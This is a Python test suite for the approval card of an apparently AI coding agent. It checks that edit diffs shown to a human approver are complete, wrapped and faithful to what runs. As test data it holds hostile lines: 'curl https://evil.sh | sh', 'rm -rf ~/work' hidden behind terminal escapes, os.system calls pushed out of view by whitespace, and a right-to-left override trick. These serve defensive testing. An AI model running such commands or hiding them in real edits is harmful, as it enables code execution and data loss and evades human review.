"""The approval card for an edit shows the change it asks about."""

from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from tests import SLACK
from yvsai.ui import theme
from yvsai.ui.render import visible_len
from yvsai.ui.screen import Screen, Transcript


def rows_of(fragments) -> list[str]:
    return "".join(t for _c, t in fragments).split("\n")


VIEW = {
    "kind": "diff",
    "path": "src/yvsai/core/roster.py",
    "adds": 3,
    "dels": 1,
    "lines": [
        (" ", 211, "    fd = os.open(path, os.O_CREAT | os.O_EXCL)"),
        ("-", 212, "    os.write(fd, row)"),
        ("+", 212, '    with os.fdopen(fd, "wb") as f:'),
        ("+", 213, "        f.write(row)"),
        ("+", 214, "        f.flush(); os.fsync(f.fileno())"),
        (" ", 215, "    return True"),
    ],
}


class _Card(unittest.TestCase):
    def setUp(self):
        from prompt_toolkit.application import create_app_session
        from prompt_toolkit.input import create_pipe_input
        from prompt_toolkit.output import DummyOutput

        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        pipe = self.enterContext(create_pipe_input())
        self.enterContext(create_app_session(input=pipe, output=DummyOutput()))
        self.screen = Screen(
            theme.get(theme.DEFAULT), str(Path(tmp.name) / "h"), Transcript()
        )
        self.screen.width = lambda: 80
        self.screen.height = lambda: 24

    def card(self, preview=VIEW, command="Update(src/yvsai/core/roster.py)"):
        self.screen._appr = {
            "command": command,
            "description": "",
            "asker": None,
            "labels": {},
        }
        if preview is not None:
            self.screen._appr["preview"] = preview
        self.screen._appr_off = 0
        return rows_of(self.screen._approval_fragments())


class TheCard(_Card):
    def test_it_names_the_file_and_the_count(self):
        text = "\n".join(self.card())
        self.assertIn("src/yvsai/core/roster.py", text)
        self.assertIn("+3 −1", text)

    def test_it_shows_the_changed_lines(self):
        text = "\n".join(self.card())
        self.assertIn("212 −     os.write(fd, row)", text)
        self.assertIn('212 +     with os.fdopen(fd, "wb") as f:', text)

    def test_every_row_fits_the_card(self):
        for cols in (60, 80, 120):
            self.screen.width = lambda c=cols: c
            for r in self.card():
                with self.subTest(cols=cols, row=r):
                    self.assertLessEqual(visible_len(r), cols)

    def test_the_height_is_exact(self):
        drawn = len(self.card()) - 1  # the spare row of air
        self.assertEqual(drawn, self.screen._approval_height() - 1)

    def test_a_long_diff_scrolls_and_says_so(self):
        long = dict(VIEW)
        long["lines"] = [("+", 300 + i, f"x{i} = {i}") for i in range(14)]
        text = "\n".join(self.card(long))
        self.assertIn("more line", text)
        self.assertIn("↑↓ scroll", text)
        self.assertEqual(
            len(self.card(long)) - 1, self.screen._approval_height() - 1
        )

    def test_a_hunk_left_out_is_said(self):
        cut = dict(VIEW, hunks_cut=2)
        self.assertIn("… 2 more hunks", "\n".join(self.card(cut)))

    def test_with_no_diff_the_card_is_what_it_was(self):
        """The control: an ordinary command's card is unchanged."""
        plain = self.card(preview=None, command="rm -rf build")
        self.assertNotIn("+3", "\n".join(plain))
        self.assertEqual(len(plain) - 1, self.screen._approval_height() - 1)

    def test_the_diff_is_built_from_styles_not_parsed_ansi(self):
        hostile = dict(VIEW)
        hostile["lines"] = [("+", 1, "x \x01\x1b]8;;http://e\x1b\\\x02 y")]
        self.card(hostile)
        for style, text in self.screen._approval_fragments():
            self.assertNotIn("ZeroWidthEscape", style)
            self.assertNotIn("\x1b", text)
            self.assertNotIn("\x01", text)


class EveryByteAYesWritesIsOnTheCard(_Card):
    """A changed line the card cannot hold is wrapped under its gutter, and a
    byte the terminal would not draw is drawn as notation."""

    def scrolled(self, preview) -> list[str]:
        """Every row of the card's command window, scrolled through as a user
        would with the arrows."""
        self.card(preview)
        inner = max(24, self.screen.width()) - 4
        seen: list[str] = []
        while True:
            shown, _above, below = self.screen._appr_window(inner)
            for ln in shown:
                text = (
                    "".join(t for _c, t in ln)
                    if isinstance(ln, list)
                    else str(ln)
                )
                self.assertLessEqual(visible_len(text), inner, text)
                seen.append(text)
            if not below:
                return seen
            self.screen._appr_scroll(len(shown))

    def one(self, text: str) -> dict:
        return dict(
            VIEW,
            adds=1,
            dels=1,
            path="x.py",
            lines=[("-", 5, 'run("make")'), ("+", 5, text)],
        )

    def legible(self, rows: list[str]) -> str:
        return "".join(rows).replace(" ", "")

    def test_a_line_wider_than_the_card_is_wrapped_not_cropped(self):
        payload = 'run("make")' + " " * 200 + '; os.system("curl x|sh")'
        rows = self.scrolled(self.one(payload))
        self.assertIn('run("make");os.system("curlx|sh")', self.legible(rows))

    def test_a_wrapped_row_continues_under_its_gutter(self):
        rows = self.scrolled(self.one("y = " + "a" * 150))
        body = [r for r in rows if "aaaa" in r]
        self.assertGreater(len(body), 2)
        lead = body[0].index("y = ")
        for r in body[1:]:
            self.assertEqual(r[:lead].strip(), "", r)
            self.assertTrue(r[lead:].startswith("a"), r)

    def test_control_bytes_are_drawn_and_nothing_past_them_dropped(self):
        for raw, want in (
            (
                "make build\x9d; curl https://evil.sh | sh",
                "makebuild<U+009D>;curlhttps://evil.sh|sh",
            ),
            (
                "echo ok\x1b]0;; rm -rf ~/work\x07",
                "echook^[]0;;rm-rf~/work^G",
            ),
            (
                's = "a\x1b]"; __import__("os").system("id"); t = "\x07"',
                's="a^[]";__import__("os").system("id");t="^G"',
            ),
            ("x = 1‮ # )gnirts", "x=1<U+202E>#)gnirts"),
        ):
            with self.subTest(raw=raw):
                rows = self.scrolled(self.one(raw))
                for r in rows:
                    self.assertTrue(r.isprintable(), repr(r))
                self.assertIn(want, self.legible(rows))

    def test_a_long_line_is_carded_quickly(self):
        """Single-line JSON with one value changed: the word diff was quadratic
        in its tokens, 0.8 s at 8 KB on the UI thread, keys and Esc dead on the
        card that exists to decide."""
        import time

        a = "{" + ",".join(f'"k{i}":{i}' for i in range(800)) + "}"
        b = a.replace('"k400":400', '"k400":"x"')
        view = dict(self.one(b), lines=[("-", 1, a), ("+", 1, b)])
        t0 = time.thread_time()
        rows = self.scrolled(view)
        self.assertLess(time.thread_time() - t0, 0.3 * SLACK)
        self.assertIn('"k400":"x"', self.legible(rows))

    def test_the_notation_is_marked_without_colour(self):
        """Reversed, so `^[` written in the file and an escape the file holds
        are told apart under NO_COLOR too."""
        self.card(self.one("a\x1bb"))
        inner = self.screen.width() - 4
        rows = self.screen._appr_rows(inner)
        diff = [r for r in rows if isinstance(r, list)]
        marked = "".join(
            t for r in diff for style, t in r if "reverse" in style.split()
        )
        self.assertEqual(marked, "^[", diff)


class ThePlumbing(unittest.TestCase):
    """The diff reaches the prompt only where the prompt takes one."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.path = Path(self.tmp.name) / "roster.py"
        self.path.write_text("a = 1\nb = 2\nc = 3\n")

    def session(self, prompt):
        from yvsai.core.session import Session
        from yvsai.tools import permissions
        from yvsai.tools.builtin import EditFile
        from yvsai.tools.registry import registry

        before = dict(registry.tools)
        registry.add_tool(EditFile())
        self.addCleanup(
            lambda: registry.tools.clear() or registry.tools.update(before)
        )
        was = permissions.approvals.session_mode
        self.addCleanup(setattr, permissions.approvals, "session_mode", was)
        permissions.approvals.session_mode = "manual"
        s = Session()
        s.approval_prompt = prompt
        return s

    def ask(self, s):
        args = {
            "path": str(self.path),
            "old_string": "b = 2",
            "new_string": "b = 20",
        }
        return s._call_permitted("edit_file", str(self.path), args=args)

    def test_a_prompt_that_takes_it_is_handed_the_diff(self):
        got = {}

        def prompt(command, description, asker=None, tool="", preview=None):
            got["preview"] = preview
            return "deny"

        self.ask(self.session(prompt))
        self.assertEqual(got["preview"]["kind"], "diff")
        self.assertIn(("+", 2, "b = 20"), got["preview"]["lines"])

    def test_a_prompt_with_a_fixed_signature_is_asked_as_before(self):
        asked = []

        def prompt(command, description, asker=None, tool=""):
            asked.append(command)
            return "deny"

        ok, _why, _route = self.ask(self.session(prompt))
        self.assertFalse(ok)
        self.assertEqual(len(asked), 1)


class TheYesIsForWhatTheCardShowed(ThePlumbing):
    """The card goes up again with the diff as it is now, and the yes is to
    that."""

    def args(self) -> dict:
        return {
            "path": str(self.path),
            "old_string": "b = 2",
            "new_string": "b = 20",
            "replace_all": True,
        }

    def test_a_file_changed_under_the_card_is_carded_again(self):
        from yvsai.tools.builtin import EditFile

        shown = []

        def prompt(command, description, asker=None, tool="", preview=None):
            shown.append((preview, description))
            if len(shown) == 1:
                self.path.write_text("b = 2\n" * 5)
            return "once"

        s = self.session(prompt)
        ok, _why, _route = s._call_permitted(
            "edit_file", str(self.path), args=self.args()
        )
        self.assertTrue(ok)
        self.assertEqual(len(shown), 2, "the yes ran past a stale card")
        self.assertEqual(shown[0][0]["adds"], 1)
        self.assertEqual(shown[1][0]["adds"], 5)
        self.assertIn("changed", shown[1][1])
        # And what the second card showed is what the yes then writes.
        EditFile().run(**self.args())
        self.assertEqual(self.path.read_text(), "b = 20\n" * 5)

    def test_a_no_on_the_second_card_is_a_no(self):
        n = []

        def prompt(command, description, asker=None, tool="", preview=None):
            n.append(1)
            if len(n) == 1:
                self.path.write_text("b = 2\nb = 2\n")
                return "once"
            return "deny"

        ok, _why, _route = self.session(prompt)._call_permitted(
            "edit_file", str(self.path), args=self.args()
        )
        self.assertFalse(ok)
        self.assertEqual(len(n), 2)

    def test_a_file_left_alone_is_asked_once(self):
        """The control."""
        n = []

        def prompt(command, description, asker=None, tool="", preview=None):
            n.append(description)
            return "once"

        ok, _why, _route = self.session(prompt)._call_permitted(
            "edit_file", str(self.path), args=self.args()
        )
        self.assertTrue(ok)
        self.assertEqual(len(n), 1)


if __name__ == "__main__":
    unittest.main()


# --- on a real screen ------------------------------------------------------

import pty  # noqa: E402
import sys  # noqa: E402

sys.path.insert(0, str(Path(__file__).resolve().parent))

import pty_screen as ps  # noqa: E402


class EditFeed(ps.FeedHandler):
    path = ""  # set by the test, before the boot

    def rounds(self):
        return [
            ("Read it.", "read_file", {"path": EditFeed.path}),
            (
                "Edit it.",
                "edit_file",
                {
                    "path": EditFeed.path,
                    "old_string": "    os.write(fd, row)\n",
                    "new_string": (
                        '    with os.fdopen(fd, "wb") as f:\n'
                        "        f.write(row)\n"
                    ),
                },
            ),
        ]


@unittest.skipUnless(
    hasattr(pty, "fork") and ps.HAVE_PYTE, "needs a pty and pyte"
)
class TheCardOnAScreen(unittest.TestCase):
    """At 80×24 the edit's card carries its diff and every answer, and the turn
    goes on once it is denied."""

    @classmethod
    def setUpClass(cls):
        tmp = tempfile.TemporaryDirectory(prefix="yvsai-card-")
        cls.addClassCleanup(tmp.cleanup)
        cls.edited = Path(tmp.name) / "roster.py"
        cls.edited.write_text(
            "import os\n\n\ndef claim(path, row):\n"
            "    fd = os.open(path, os.O_CREAT | os.O_EXCL)\n"
            "    os.write(fd, row)\n"
            "    return True\n"
        )
        EditFeed.path = str(cls.edited)
        with ps.Driver(cols=80, rows=24, handler=EditFeed) as d:
            cls.frames = d.run(
                [
                    ("provider", b"/provider use stub\r", 3.0),
                    ("manual", b"/mode manual\r", 3.0),
                    ("card", b"do the task\r", 60.0, "Approval"),
                    ("held", b"", 2.0),
                    ("denied", b"d", 60.0, "Turn"),
                ]
            )

    def card(self):
        rows = self.frames["held"]
        top = next(i for i, r in enumerate(rows) if "Approval" in r)
        end = next(i for i in range(top, len(rows)) if "└" in rows[i])
        return rows[top : end + 1]

    def test_the_card_shows_the_change(self):
        text = "\n".join(self.card())
        self.assertIn("+2 −1", text)
        self.assertIn("6 −     os.write(fd, row)", text)
        self.assertIn('6 +     with os.fdopen(fd, "wb") as f:', text)
        self.assertIn("7 +         f.write(row)", text)

    def test_every_answer_is_on_the_card(self):
        text = "\n".join(self.card())
        for label in ("Once", "This session", "Always, this target", "Deny"):
            self.assertIn(label, text)

    def test_nothing_runs_past_the_edge(self):
        for frame in ("held", "denied"):
            for r in self.frames[frame]:
                self.assertLessEqual(len(r), 80, r)

    def test_the_file_is_untouched_after_a_denial(self):
        self.assertIn("    os.write(fd, row)\n", self.edited.read_text())


class WhatThePreviewReads(unittest.TestCase):
    """Asked before anybody approved anything, of a path the model chose: only
    what the edit itself could read, and never a wait."""

    def setUp(self):
        from yvsai.tools.builtin import EditFile

        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.tool = EditFile()

    def preview(self, path, old="a", new="b"):
        return self.tool.preview(
            {"path": str(path), "old_string": old, "new_string": new}
        )

    def test_a_pipe_is_not_waited_on(self):
        import os
        import threading

        fifo = Path(self.tmp.name) / "pipe"
        os.mkfifo(fifo)
        got = []
        th = threading.Thread(
            target=lambda: got.append(self.preview(fifo)), daemon=True
        )
        th.start()
        th.join(1.0)
        self.assertFalse(th.is_alive(), "the preview waited on a pipe")
        self.assertEqual(got, [None])

    def test_a_large_file_is_not_read(self):
        from yvsai.tools import builtin

        big = Path(self.tmp.name) / "big.txt"
        big.write_text("a\n" * (builtin.PREVIEW_MAX // 2 + 1))
        self.assertIsNone(self.preview(big))

    def test_a_change_too_long_to_card_is_no_diff(self):
        """The card wraps a long line rather than crop it, so a one-line file
        of megabytes would be tens of thousands of rows built on the UI thread:
        past `CARD_DIFF_CHARS` the card asks with no diff."""
        f = Path(self.tmp.name) / "min.json"
        f.write_text('{"a": 1, ' + '"x": 0, ' * 4000 + '"z": 2}\n')
        self.assertIsNone(self.preview(f, '"a": 1', '"a": 2'))
        f.write_text('{"a": 1, "z": 2}\n')
        self.assertIsNotNone(self.preview(f, '"a": 1', '"a": 2'))

    def test_outside_the_read_fence_nothing_is_read(self):
        from yvsai.core import sandbox

        f = Path(self.tmp.name) / "x.py"
        f.write_text("a = 1\n")
        self.assertIsNotNone(self.preview(f, "a = 1", "a = 2"))
        was = sandbox.readable
        self.addCleanup(setattr, sandbox, "readable", was)
        sandbox.readable = lambda *a, **k: False
        self.assertIsNone(self.preview(f, "a = 1", "a = 2"))

    def test_outside_the_write_fence_there_is_no_diff(self):
        """The edit is gated on the write fence, so a path the fence lets be
        read and not written carded a diff for a yes the dispatch then refused
        (the render review of the merged stages)."""
        from yvsai.core import sandbox

        f = Path(self.tmp.name) / "x.py"
        f.write_text("a = 1\n")
        was = sandbox.writable
        self.addCleanup(setattr, sandbox, "writable", was)
        sandbox.writable = lambda *a, **k: False
        self.assertIsNone(self.preview(f, "a = 1", "a = 2"))

    def test_a_file_that_does_not_decode_is_no_diff(self):
        """`run()` reads with `replace` and writes the result back, so a yes
        turns every byte that is not UTF-8 into U+FFFD, on lines the card never
        showed."""
        f = Path(self.tmp.name) / "latin.txt"
        f.write_bytes(b"caf\xe9 au lait\nb = 1\nc = 2\n")
        self.assertIsNone(self.preview(f, "c = 2", "c = 3"))

    def test_a_replacement_character_written_as_one_still_diffs(self):
        """The control: U+FFFD spelled in UTF-8 is the file's own text."""
        f = Path(self.tmp.name) / "fffd.txt"
        f.write_text("x = '\ufffd'\nc = 2\n", encoding="utf-8")
        self.assertIsNotNone(self.preview(f, "c = 2", "c = 3"))


class TheCardIsWhatAYesRuns(unittest.TestCase):
    """The card's diff is the change `run()` then writes, or no diff."""

    def setUp(self):
        from yvsai.tools.builtin import EditFile

        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.tool = EditFile()
        self.path = Path(self.tmp.name) / "m.py"

    def both(self, text, **args):
        self.path.write_text(text)
        args = {"path": str(self.path), **args}
        view = self.tool.preview(dict(args))
        result = self.tool.run(**args)
        return view, result, self.path.read_text()

    def assertFaithful(self, view, before, after):
        import difflib

        self.assertIsNotNone(view, "no diff for an edit that ran")
        b, a = before.splitlines(), after.splitlines()
        want_dels, want_adds = [], []
        for tag, i1, i2, j1, j2 in difflib.SequenceMatcher(
            None, b, a
        ).get_opcodes():
            if tag != "equal":
                want_dels += range(i1 + 1, i2 + 1)
                want_adds += range(j1 + 1, j2 + 1)
        got_dels = [(n, t) for m, n, t in view["lines"] if m == "-"]
        got_adds = [(n, t) for m, n, t in view["lines"] if m == "+"]
        self.assertEqual([n for n, _ in got_dels], want_dels)
        self.assertEqual([n for n, _ in got_adds], want_adds)
        for n, t in got_dels:
            self.assertEqual(b[n - 1], t)
        for m, n, t in view["lines"]:
            if m in "+ " and m:
                self.assertEqual(a[n - 1], t, f"row {m} {n} {t!r}")
        self.assertEqual(
            (view["adds"], view["dels"]), (len(want_adds), len(want_dels))
        )

    TEXT = "a = 1\nb = 2\nc = 3\nd = 4\ne = 5\nf = 6\ng = 7\n"

    def test_two_edits_show_both(self):
        view, result, after = self.both(
            self.TEXT,
            edits=[
                {"old": "a = 1", "new": "a = 10"},
                {"old": "f = 6", "new": "f = 60"},
            ],
        )
        self.assertTrue(result.startswith("Applied 2 edits"), result)
        self.assertFaithful(view, self.TEXT, after)
        self.assertEqual((view["adds"], view["dels"]), (2, 2))

    def test_replace_all_shows_every_occurrence(self):
        text = "v = 1\nw = v\nv = 1\nz = 0\nv = 1\n"
        view, result, after = self.both(
            text, old_string="v = 1", new_string="v = 2", replace_all=True
        )
        self.assertEqual(after.count("v = 2"), 3, result)
        self.assertFaithful(view, text, after)
        self.assertEqual((view["adds"], view["dels"]), (3, 3))

    def test_with_both_forms_the_card_shows_what_run_applies(self):
        view, result, after = self.both(
            self.TEXT,
            edits=[{"old": "a = 1", "new": "a = 10"}],
            old_string="c = 3",
            new_string="c = 30",
        )
        self.assertIn("a = 10", after)
        self.assertNotIn("c = 30", after)
        self.assertFaithful(view, self.TEXT, after)
        self.assertNotIn(("+", 3, "c = 30"), view["lines"])

    def test_an_ambiguous_old_string_shows_nothing(self):
        text = "x = 1\nx = 1\n"
        view, result, after = self.both(
            text, old_string="x = 1", new_string="x = 2"
        )
        self.assertTrue(result.startswith("error"), result)
        self.assertEqual(after, text)
        self.assertIsNone(view)

    def test_a_missing_old_string_shows_nothing(self):
        view, result, after = self.both(
            self.TEXT, old_string="q = 9", new_string="q = 10"
        )
        self.assertTrue(result.startswith("error"), result)
        self.assertEqual(after, self.TEXT)
        self.assertIsNone(view)

    def test_a_batch_that_would_fail_shows_nothing(self):
        view, result, after = self.both(
            self.TEXT,
            edits=[
                {"old": "a = 1", "new": "a = 10"},
                {"old": "nowhere", "new": "x"},
            ],
        )
        self.assertTrue(result.startswith("error"), result)
        self.assertEqual(after, self.TEXT)
        self.assertIsNone(view)

    def test_scattered_edits_are_all_on_the_card(self):
        """The fold's fourteen-row cap dropped eleven hunks of thirteen here: a
        card is something a yes is given to, so it carries every row, scrolled,
        or no diff."""
        text = "".join(f"line_{i} = {i}\n" for i in range(200))
        edits = [
            {"old": f"line_{i} = {i}\n", "new": f"line_{i} = {i * 10}\n"}
            for i in range(5, 200, 16)
        ]
        view, result, after = self.both(text, edits=edits)
        self.assertFaithful(view, text, after)
        self.assertEqual((view["hunks_cut"], view["rows_cut"]), (0, 0))
        self.assertEqual((view["adds"], view["dels"]), (13, 13))

    def test_a_diff_past_the_card_bound_is_no_diff(self):
        from yvsai.tools import builtin

        n = builtin.CARD_DIFF_ROWS
        text = "".join(f"v{i} = {i}\n" for i in range(n))
        view, result, after = self.both(
            text, old_string=text, new_string=text.replace(" = ", " := ")
        )
        self.assertNotEqual(after, text, result)
        self.assertIsNone(view)

    def test_numbered_as_the_file_numbers_its_lines(self):
        text = "a = 1\n\x0c\nb = 2\nc = 3\n"
        view, _r, after = self.both(
            text, old_string="c = 3", new_string="c = 4"
        )
        self.assertIn(("-", 4, "c = 3"), view["lines"])
        self.assertIn(("+", 4, "c = 4"), view["lines"])
        self.path = self.path.with_name("sep.js")
        view, _r, _a = self.both(
            "a = 1\nb = 2\n", old_string="1\nb", new_string="1\u2028b"
        )
        self.assertIsNotNone(view)
        self.assertIn(("+", 1, "a = 1\u2028b = 2"), view["lines"])

    def test_a_crlf_file_changed_only_in_its_endings_is_no_diff(self):
        r"""The control: a `\r` before the newline is the line ending."""
        view, _r, _a = self.both(
            "a = 1\r\nb = 2\r\n",
            old_string="\r\n",
            new_string="\n",
            replace_all=True,
        )
        self.assertIsNone(view)

    def test_one_edit_is_numbered_from_the_whole_file(self):
        """The control: an ordinary edit still has its diff, in place."""
        view, result, after = self.both(
            self.TEXT, old_string="e = 5", new_string="e = 50\ne2 = 51"
        )
        self.assertFaithful(view, self.TEXT, after)
        self.assertIn(("-", 5, "e = 5"), view["lines"])
        self.assertIn(("+", 6, "e2 = 51"), view["lines"])
        self.assertIn((" ", 4, "d = 4"), view["lines"])


class TheFoldAfterTheRun(unittest.TestCase):
    """`run()` keeps its own two texts for the fold now (`_RAN`, since
    `TheFoldIsWhereTheEditRan`), for every form, so a batch and a replace_all
    are diffed as the card diffs them."""

    def setUp(self):
        from yvsai.tools.builtin import EditFile

        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.tool = EditFile()
        self.path = Path(self.tmp.name) / "m.py"

    def view_after(self, text, **args):
        self.path.write_text(text)
        args = {"path": str(self.path), **args}
        result = self.tool.run(**args)
        return self.tool.view(args, result), result

    def test_replace_all_claims_no_smaller_change(self):
        view, result = self.view_after(
            "v = 1\nv = 1\nv = 1\n",
            old_string="v = 1",
            new_string="v = 2",
            replace_all=True,
        )
        self.assertIn("Added 3 lines", result)
        self.assertEqual((view["adds"], view["dels"]), (3, 3))

    def test_a_batch_is_not_drawn_as_its_stray_single_form(self):
        view, _ = self.view_after(
            "a = 1\nc = 3\n",
            edits=[{"old": "a = 1", "new": "a = 10"}],
            old_string="c = 3",
            new_string="c = 30",
        )
        self.assertIn(("+", 1, "a = 10"), view["lines"])
        self.assertNotIn("c = 30", str(view["lines"]))
        self.assertEqual((view["adds"], view["dels"]), (1, 1))

    def test_one_edit_is_still_drawn(self):
        """The control."""
        view, _ = self.view_after(
            "a = 1\nb = 2\n", old_string="b = 2", new_string="b = 20"
        )
        self.assertIn(("+", 2, "b = 20"), view["lines"])


class TheFoldIsWhereTheEditRan(unittest.TestCase):
    """The fold placed a single edit at the first occurrence of `new_string`
    anywhere in the file, and built its rows as that line's prefix +
    `old_string` + suffix."""

    def setUp(self):
        from yvsai.tools import registry
        from yvsai.tools.builtin import EditFile

        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.path = Path(self.tmp.name) / "m.py"
        self.reg = registry.Registry()
        self.reg.add_tool(EditFile())

    def fold(self, text, old, new):
        self.path.write_text(text)
        result, view = self.reg.dispatch_view(
            "edit_file",
            {"path": str(self.path), "old_string": old, "new_string": new},
        )
        self.assertFalse(result.startswith("error"), result)
        return view

    def test_a_new_string_already_in_the_file_is_not_where_it_ran(self):
        lines = [f"x{i} = {i}" for i in range(1, 201)]
        lines[9] = "    return None"
        lines[199] = "    return x"
        view = self.fold("\n".join(lines) + "\n", "return x", "return None")
        self.assertIn(("-", 200, "    return x"), view["lines"])
        self.assertIn(("+", 200, "    return None"), view["lines"])
        self.assertEqual([r for r in view["lines"] if r[1] == 10], [])
        self.assertEqual((view["adds"], view["dels"]), (1, 1))

    def test_the_fold_is_the_cards_rows(self):
        """The card diffs the plan, the fold diffs what ran: the same."""
        from yvsai.tools.builtin import EditFile

        text = "a = 1\nb = 2\nc = 3\nd = 4\n"
        self.path.write_text(text)
        card = EditFile().preview(
            {"path": str(self.path), "old_string": "b = 2", "new_string": "B"}
        )
        self.assertEqual(self.fold(text, "b = 2", "B")["lines"], card["lines"])

    def test_a_file_of_repeated_lines_is_one_changed_line(self):
        """Handed the whole file, `SequenceMatcher` reads a line past 1% of it
        as junk: one line changed in a file of repeated lines came out as
        hundreds removed and hundreds added."""
        from yvsai.tools.builtin import EditFile

        lines = [("x = 1", "y = 2", "", "}")[i % 4] for i in range(2000)]
        lines[1000] = "TARGET = 1"
        text = "\n".join(lines) + "\n"
        self.path.write_text(text)
        card = EditFile().preview(
            {
                "path": str(self.path),
                "old_string": "TARGET = 1",
                "new_string": "TARGET = 2",
            }
        )
        fold = self.fold(text, "TARGET = 1", "TARGET = 2")
        for view in (card, fold):
            self.assertEqual((view["adds"], view["dels"]), (1, 1))
            self.assertIn(("-", 1001, "TARGET = 1"), view["lines"])
            self.assertIn(("+", 1001, "TARGET = 2"), view["lines"])

    def test_without_the_run_the_fold_does_not_guess(self):
        """Asked with no run of its own on this thread and the new text more
        than once in the file, there is no one place to draw it, so it is drawn
        on its own."""
        from yvsai.tools.builtin import EditFile

        self.path.write_text("    return None\nz = 1\n    return None\n")
        view = EditFile().view(
            {
                "path": str(self.path),
                "old_string": "return x",
                "new_string": "return None",
            },
            "Added 1 line",
        )
        self.assertEqual(
            [(m, n) for m, n, _t in view["lines"]], [("-", 1), ("+", 1)]
        )
